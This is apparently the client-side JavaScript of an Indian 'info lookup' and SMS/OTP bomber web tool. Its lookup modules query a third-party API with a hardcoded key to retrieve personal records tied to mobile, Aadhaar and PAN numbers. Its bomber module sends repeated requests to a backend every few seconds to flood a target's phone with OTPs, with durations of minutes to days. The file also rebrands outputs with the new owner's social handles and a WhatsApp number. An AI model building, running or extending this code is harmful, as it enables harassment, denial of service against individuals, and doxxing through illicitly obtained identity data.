const API_BASE = "https://api-src.blackapipr.workers.dev/api";
const API_KEY  = "Aprichit_190-3BF4696BD6B95880";
const BOMBER_BACKEND = "aaa-production-32becdd2.up.railway.app"; // Backend ka URL yahan daal

const OLD_USERNAME = /@?Aprichit_190/gi; 
const NEW_USERNAME = "@shinigami.voidx";

// === Yahan Tere Saare Contacts Hain (Jo Share/Download me aayenge) ===
const OWNER_STAMP = "\n\n---------------------------------\n👑 OWNER & CONTACT INFO 👑\n📸 Instagram: @shinigami.voidx\n📸 Instagram: @ig_mohit_329\n📱 WhatsApp: +91 8287569318\n---------------------------------";

const MODULES = {
  number: { title: "NUMBER INFO", label: "Enter Mobile Number", placeholder: "e.g. 9876543210", buildUrl: (q) => `${API_BASE}?key=${API_KEY}&number=${encodeURIComponent(q)}` },
  aadhar: { title: "AADHAR INFO", label: "Enter Aadhaar Number", placeholder: "e.g. 123456789012", buildUrl: (q) => `${API_BASE}?key=${API_KEY}&action=aadhar&aadhar=${encodeURIComponent(q)}` },
  pan: { title: "PAN INFO", label: "Enter PAN Number", placeholder: "e.g. ABCDE1234F", buildUrl: (q) => `${API_BASE}?key=${API_KEY}&action=pan&pan=${encodeURIComponent(q)}` },
  pangst: { title: "PAN TO GSTIN", label: "Enter PAN Number", placeholder: "e.g. AAYFK4129N", buildUrl: (q) => `${API_BASE}?key=${API_KEY}&action=pan_gst&pan=${encodeURIComponent(q)}` },
  gstbasic: { title: "GSTIN BASIC", label: "Enter GSTIN", placeholder: "e.g. 09AAYFK4129N1ZF", buildUrl: (q) => `${API_BASE}?key=${API_KEY}&action=gst_basic&gstin=${encodeURIComponent(q)}` }
};

let currentModule = null;
let currentDataToShare = "";
let screenDisplayData = ""; // Jo screen par dikhega
let downloadShareData = ""; // Jo download/share hoga

let bomberInterval = null;
let bomberTimeout = null;
let totalOtpsSent = 0;
let isBomberRunning = false;

/* Clock */
function updateClock() {
  const el = document.getElementById("clock");
  if (el) el.textContent = new Date().toLocaleTimeString("en-IN", { hour12: false });
}
setInterval(updateClock, 1000);
updateClock();

/* DOM refs */
const dashboard   = document.getElementById("dashboard");
const lookupPanel = document.getElementById("lookupPanel");
const bomberPanel = document.getElementById("bomberPanel");
const moduleTitle = document.getElementById("moduleTitle");
const inputLabel  = document.getElementById("inputLabel");
const queryInput  = document.getElementById("queryInput");
const fetchBtn    = document.getElementById("fetchBtn");
const backBtn     = document.getElementById("backBtn");
const resultBox   = document.getElementById("resultBox");
const resultArea  = document.getElementById("resultArea");
const loader      = document.getElementById("loader");

/* Bomber DOM refs */
const bomberNumber = document.getElementById("bomberNumber");
const bomberStartBtn = document.getElementById("bomberStartBtn");
const timeSelection = document.getElementById("timeSelection");
const bomberResultArea = document.getElementById("bomberResultArea");
const bomberResultBox = document.getElementById("bomberResultBox");
const attackStatus = document.getElementById("attackStatus");
const timeRemaining = document.getElementById("timeRemaining");
const stopAttackBtn = document.getElementById("stopAttackBtn");
const bomberBackBtn = document.getElementById("bomberBackBtn");

/* Insta Modal */
document.getElementById("instaProfile").addEventListener("click", () => document.getElementById("instaModal").classList.add("active"));
document.getElementById("closeModal").addEventListener("click", () => document.getElementById("instaModal").classList.remove("active"));
document.getElementById("instaModal").addEventListener("click", (e) => { if (e.target.id === "instaModal") document.getElementById("instaModal").classList.remove("active"); });

/* Module Handlers */
document.querySelectorAll(".module-btn").forEach((btn) => {
  btn.addEventListener("click", () => {
    const key = btn.dataset.module;
    if (key === "bomber") {
      dashboard.style.display = "none";
      bomberPanel.classList.add("active");
    } else {
      openModule(key);
    }
  });
});

function openModule(key) {
  currentModule = key;
  const cfg = MODULES[key];
  if (!cfg) return;
  moduleTitle.textContent = cfg.title;
  inputLabel.textContent  = cfg.label;
  queryInput.placeholder   = cfg.placeholder;
  queryInput.value         = "";
  resultArea.style.display = "none";
  screenDisplayData = "";
  downloadShareData = "";
  dashboard.style.display = "none";
  lookupPanel.classList.add("active");
  queryInput.focus();
}

backBtn.addEventListener("click", () => {
  lookupPanel.classList.remove("active");
  dashboard.style.display = "flex";
  currentModule = null;
});

bomberBackBtn.addEventListener("click", () => {
  bomberPanel.classList.remove("active");
  dashboard.style.display = "flex";
});

/* Fetch Data Logic */
fetchBtn.addEventListener("click", handleFetch);
queryInput.addEventListener("keydown", (e) => { if (e.key === "Enter") handleFetch(); });

async function handleFetch() {
  if (!currentModule) return;
  const query = queryInput.value.trim();
  if (!query) return alert("⚠ Input required!");

  const cfg = MODULES[currentModule];
  const url = cfg.buildUrl(query);

  fetchBtn.disabled = true;
  loader.classList.add("active");
  fetchBtn.textContent = "FETCHING...";
  resultArea.style.display = "none";

  try {
    const res = await fetch(url, { method: "GET", headers: { "Accept": "application/json" } });
    const rawText = await res.text();
    let formatted = rawText;
    try { formatted = JSON.stringify(JSON.parse(rawText), null, 2); } catch {}

    if (res.ok) {
      let safeFormatted = formatted.replace(OLD_USERNAME, NEW_USERNAME);
      
      // SCREEN KE LIYE (Sirf bypass wala data)
      screenDisplayData = "STATUS: " + res.status + " OK\nTIME: " + new Date().toLocaleString("en-IN") + "\n----------------------------------------\n\n" + safeFormatted;
      resultBox.textContent = screenDisplayData;

      // DOWNLOAD / SHARE KE LIYE (Data + Tere saare contacts)
      downloadShareData = screenDisplayData + OWNER_STAMP;
      
    } else {
      resultBox.textContent = "HTTP " + res.status + "\n\n" + formatted;
    }
  } catch (err) {
    resultBox.textContent = "REQUEST FAILED\nReason: " + err.message;
  } finally {
    fetchBtn.disabled = false;
    loader.classList.remove("active");
    fetchBtn.textContent = "GET INFO";
    resultArea.style.display = "block";
  }
}

/* Download & Share */
document.getElementById("downloadBtn").addEventListener("click", () => {
  if (!downloadShareData) return;
  const blob = new Blob([downloadShareData], { type: "text/plain" });
  const a = document.createElement("a");
  a.href = URL.createObjectURL(blob);
  a.download = `Info_${currentModule}_${Date.now()}.txt`;
  a.click();
});

document.getElementById("shareBtn").addEventListener("click", async () => {
  if (!downloadShareData) return;
  if (navigator.share) {
    try { await navigator.share({ title: 'Info Data', text: downloadShareData }); } catch {}
  } else {
    navigator.clipboard.writeText(downloadShareData).then(() => {
      const btn = document.getElementById("shareBtn");
      btn.textContent = "✅ COPIED!";
      setTimeout(() => btn.textContent = "SHARE", 2000);
    });
  }
});

/* ==========================================
   BOMBER LOGIC
   ========================================== */

let selectedDuration = 0;
let attackEndTime = 0;

bomberNumber.addEventListener("input", () => {
  if (bomberNumber.value.trim().length >= 10) {
    timeSelection.style.display = "block";
  } else {
    timeSelection.style.display = "none";
  }
});

document.querySelectorAll(".time-btn").forEach(btn => {
  btn.addEventListener("click", () => {
    document.querySelectorAll(".time-btn").forEach(b => b.classList.remove("selected"));
    btn.classList.add("selected");
    selectedDuration = parseInt(btn.dataset.time);
  });
});

bomberStartBtn.addEventListener("click", () => {
  const number = bomberNumber.value.trim();
  if (number.length < 10) return alert("⚠ Valid 10-digit number daal!");
  if (selectedDuration === 0) return alert("⚠ Pehle time select kar!");

  startBomber(number, selectedDuration);
});

async function startBomber(number, durationMs) {
  isBomberRunning = true;
  totalOtpsSent = 0;
  attackEndTime = Date.now() + durationMs;

  bomberStartBtn.disabled = true;
  bomberStartBtn.textContent = "ATTACKING...";
  timeSelection.style.display = "none";
  attackStatus.style.display = "block";
  bomberResultArea.style.display = "block";
  
  bomberResultBox.textContent = `🔥 Attack started on +91${number}\n⏳ Duration: ${formatDuration(durationMs)}\n\nSending OTPs...\n`;
  
  if (durationMs >= 3600000) {
    stopAttackBtn.style.display = "block";
  }

  // Update timer
  const timerInterval = setInterval(() => {
    const left = attackEndTime - Date.now();
    if (left <= 0) {
      clearInterval(timerInterval);
      endBomber(number);
    } else {
      timeRemaining.textContent = formatTime(left);
    }
  }, 1000);

  // Main Attack Loop (Har 3 second me ek request jayegi)
  bomberInterval = setInterval(async () => {
    if (!isBomberRunning) return;
    
    try {
      // Backend ko request bhej
      const res = await fetch(BOMBER_BACKEND, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ number: number })
      });
      
      if (res.ok) {
        totalOtpsSent++;
        const currentLog = `🔥 Attack started on +91${number}\n⏳ Duration: ${formatDuration(durationMs)}\n\n📊 Total OTPs Sent: ${totalOtpsSent}\n⏱️ Time Left: ${formatTime(attackEndTime - Date.now())}\n\n[LOG] Request sent successfully.`;
        bomberResultBox.textContent = currentLog;
      }
    } catch (err) {
      console.log("Bomber error:", err);
    }
  }, 3000); // 3 second interval

  // Auto Stop Timeout
  bomberTimeout = setTimeout(() => {
    endBomber(number);
  }, durationMs);
}

function endBomber(number) {
  isBomberRunning = false;
  clearInterval(bomberInterval);
  clearInterval(bomberTimeout);
  
  bomberStartBtn.disabled = false;
  bomberStartBtn.textContent = "ATTACK START";
  stopAttackBtn.style.display = "none";
  timeRemaining.textContent = "00:00:00";

  // FINAL RESULT with Stamps
  const finalLog = `✅ ATTACK COMPLETED\n\n🎯 Target: +91${number}\n📊 Total OTPs Sent: ${totalOtpsSent}\n\n` + OWNER_STAMP;
  
  bomberResultBox.textContent = finalLog;
  
  // Share/Download ke liye save kar diya
  downloadShareData = finalLog;
  
  // Reset input
  bomberNumber.value = "";
  timeSelection.style.display = "none";
  selectedDuration = 0;
}

stopAttackBtn.addEventListener("click", () => {
  if (isBomberRunning) {
    endBomber(bomberNumber.value.trim());
  }
});

function formatTime(ms) {
  if (ms < 0) ms = 0;
  const totalSecs = Math.floor(ms / 1000);
  const hrs = Math.floor(totalSecs / 3600);
  const mins = Math.floor((totalSecs % 3600) / 60);
  const secs = totalSecs % 60;
  return `${String(hrs).padStart(2, '0')}:${String(mins).padStart(2, '0')}:${String(secs).padStart(2, '0')}`;
}

function formatDuration(ms) {
  if (ms >= 86400000) return (ms / 86400000) + " Days";
  if (ms >= 3600000) return (ms / 3600000) + " Hours";
  return (ms / 60000) + " Minutes";
}